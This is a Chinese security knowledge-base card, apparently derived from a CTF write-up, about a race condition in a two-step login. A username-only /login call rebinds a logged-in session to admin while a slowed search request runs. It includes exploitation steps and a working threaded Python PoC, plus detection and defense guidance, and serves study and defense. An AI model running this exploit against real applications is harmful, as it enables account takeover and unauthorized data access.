---
id: web-generic-race-condition-two-step-login-session-user-uid-swap
title: 两步登录竞态改写 session.user_uid：/login 仅凭用户名把同一 session 行改绑 admin 且置 logged_in=FALSE，已过 is_logged_in 的耗时请求重读后以 admin 身份执行
type: scenario
domain: web
path: web/generic/race-condition
technique: two-step-login-session-user-uid-toctou-race
tags:
- web
- race-condition
- toctou
- session
- authentication
- login
- plpgsql
- postgresql
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T21:51:14+08:00'
  notes: 已对照原文全文与图片核对：handle_post_login 的 ON CONFLICT DO UPDATE 改绑 user_uid、handle_post_search 中 is_logged_in 与读取 session.user_uid 分离、query_to_tsquery 拉长窗口及 exp 流程均与原文 SQL 一致；PoC 中检索关键词已泛化为 keyword（不含原文题目关键词）；原文无受影响版本与 CVE。
url: /docs/web/generic/race-condition/web-generic-race-condition-two-step-login-session-user-uid-swap/
draft: false
kb_aliases:
- 登录 session 竞态
- 两步登录 TOCTOU
- session.user_uid 改写
- logged_in FALSE 竞态
- 登录流程换身份竞态
- session_uid TOCTOU
---

## 一句话结论

两步式登录里，第一步 `POST /login`（只凭用户名）用 `INSERT ... ON CONFLICT (uid) DO UPDATE SET user_uid=<用户名对应 uid>, logged_in=FALSE` 直接改写 cookie 所指 session 行的归属；而 `is_logged_in()` 校验与随后读取 `session.user_uid` 是两次独立查询（中间夹着可被拖慢的 `query_to_tsquery`）。攻击者用自己的已登录 session 发起耗时请求（已通过 is_logged_in），同时用同一 cookie 把 `/login` 的 username 填成 admin 改写该 session 行，耗时请求随后重读到的 `session.user_uid` 就变成 admin，从而以管理员身份完成搜索等操作。

## 原理

- 应用用 PL/pgSQL 触发器实现 HTTP 路由与业务（HTTP 请求写入 `web.request` 表，触发器解析并生成响应）。
- **登录流程**：
  - `web.handle_post_login()`：读 cookie `session` 得 `session_uid`；按提交的 username 查询 `web.user.uid`；用户存在则
    `INSERT INTO web.session (uid, user_uid, logged_in) VALUES (COALESCE(session_uid, uuid_generate_v4()), form_user_uid, FALSE) ON CONFLICT (uid) DO UPDATE SET user_uid = form_user_uid, logged_in = FALSE RETURNING uid INTO session_uid`，`set_cookie('session', session_uid)`，跳 `/login/password`。
  - `web.handle_post_login_password()`：再读 cookie session；用 `usr.uid = session.user_uid` 连接 `web.user` 与 `web.session`，`usr.password_hash = crypt(form_password, usr.password_hash)` 成功才 `UPDATE web.session SET logged_in = TRUE`。
  - `web.is_logged_in(request_uid)`：`SELECT logged_in FROM web.session WHERE uid = session_uid`。
  - `web.handle_post_search()`：① `IF NOT web.is_logged_in(NEW.uid) THEN redirect '/login'`；② 取表单 `query` 后执行 `web.query_to_tsquery(query_string)`；③ 才 `SELECT web.get_cookie(NEW.uid,'session')::uuid INTO session_uid`，再 `SELECT session.user_uid FROM web.session WHERE uid = session_uid INTO user_uid`；④ 以 `user_uid` 过滤 `web.note`（`usr.uid = user_uid AND note.search @@ query`）返回结果。
- **缺陷**：`is_logged_in` 读到的 `logged_in=TRUE` 与后面读到的 `user_uid` 不是同一时刻的状态（两次查询、无锁、无快照一致性）；且第一步登录允许把已存在的 session 行改绑到任意用户名对应的 uid（`ON CONFLICT DO UPDATE user_uid`）。攻击者自己的 session 原本 `logged_in=TRUE`：耗时请求在 ① 通过校验；并发的 `POST /login username=admin` 把该 session 的 `user_uid` 改成 admin；耗时请求在 ③ 读到的就是 admin 的 uid，④ 按 admin 查询——以管理员身份执行。
- **放大窗口**：步②的 `query_to_tsquery(query_string)` 会处理攻击者提交的 query，传入很长的 query（原文 exp：`" \"<term>\" or "` 重复 10 次 + ` " \"<term>\" "`）让解析变慢，使 `POST /login username=admin` 的更新能落在 ① 与 ③ 之间。
- **原文 exp**：先用自己的账号（test/123）正常登录拿到 `logged_in=TRUE` 的 session（`requests.session` 保存 cookie）；线程 t1 反复 `POST /search`（长 query），线程 t2 `POST /login` username=admin（同一 session cookie，不需要密码、也不需要访问 `/login/password`）。t1 返回不再含 "no result" 时就拿到 admin 的搜索结果。用两个线程就能命中，属可复现的竞态。

## 触发条件

- 两步登录：第一步只凭用户名就在服务端建立/改写 session 行，`user_uid` 可被后续请求改绑；
- 鉴权校验（`is_logged_in`）与业务中实际身份读取分离（两次独立读，中间存在可耗时操作）；
- session cookie 指向的 session 行可被并发请求修改（无锁/无版本）；
- 存在可控耗时的操作（长 query 的 tsquery 解析）来拉大窗口；
- 攻击者拥有任意一个可登录账号（或可注册）。

## 利用步骤

1. 正常登录自己的低权限账号：`POST /login username=test` → `POST /login/password password=123`，拿到 `logged_in=TRUE` 的 session cookie。
2. 线程 A：用同一 session 循环 `POST /search`，`query` 填超长 tsquery（如 `" \"keyword\" or "` 重复多次）使 `query_to_tsquery` 耗时；该请求在 `is_logged_in` 时仍为 TRUE。
3. 线程 B：用同一 session cookie（同一个 `requests.Session`）`POST /login`，`username=admin`（不带密码）→ 触发 `ON CONFLICT DO UPDATE`，把该 session 的 `user_uid` 改成 admin 的 uid、`logged_in=FALSE`。
4. 线程 A 的请求在 ① 之后、③ 之前被命中：随后 `SELECT session.user_uid` 读到 admin 的 uid，搜索按 admin 身份执行，返回 admin 的笔记（含 flag）。
5. 未命中（返回 "no result"）则线程 A 继续重试。

## PoC

```python
import requests, threading

s = requests.session()

def login(username):
    s.post("http://<target>/login", data={"username": username})

def login_password(password):
    s.post("http://<target>/login/password", data={"password": password})

def query(condition):
    while True:
        res = s.post("http://<target>/search", data={"query": condition})
        if "no result" not in res.text:
            print(res.text)          # 以 admin 身份拿到的搜索结果
            break
        elif res.status_code != 200:
            break

login("test"); login_password("123")

t1 = threading.Thread(target=query, args=(" \"keyword\" or " * 10 + " \"keyword\" ",))
t1.start()
t2 = threading.Thread(target=login, args=("admin",))
t2.start()
```

## 变体与关联

- 同应用的目录遍历卡：[[web-generic-file-inclusion-plpgsql-pg-read-file-static-path-traversal]]。
- 泛化：任何“第一步登录”直接 upsert session 行（`ON CONFLICT ... DO UPDATE SET user_uid=...`）、且鉴权与身份读取分离的应用，都可能被同类 TOCTOU 换身份；对照 [[web-generic-race-condition-pickle-audit-save-before-check-toctou]]、[[web-generic-race-condition-transaction-status-toctou-limit-bypass]]。
- 变体：并发 `POST /login` 也可直接把受害者同 session 的 `logged_in` 置 FALSE（掉线，属 DoS，未单列）；若业务读取身份只用一次查询且带 `logged_in=TRUE` 条件则不受影响。

## 检测与防御

- 检测：同一 session cookie 极短时间内既发起业务请求又 `POST /login`（username 与当前登录用户不同）；只提交 username 的 `/login` 请求把既有 session 的 user_uid 改掉；`web.session` 的 `user_uid`/`logged_in` 在请求处理中途变更。
- 防御：第一步登录仅在无 session 或 session 属于同一用户时复用，不允许改绑已登录 session 的 `user_uid`；把鉴权与身份读取合并成同一条 SQL / 同一事务快照（`SELECT logged_in, user_uid FROM web.session WHERE uid = ...` 一次取出再校验）；对 session 行加锁或加版本号；敏感操作二次鉴权。
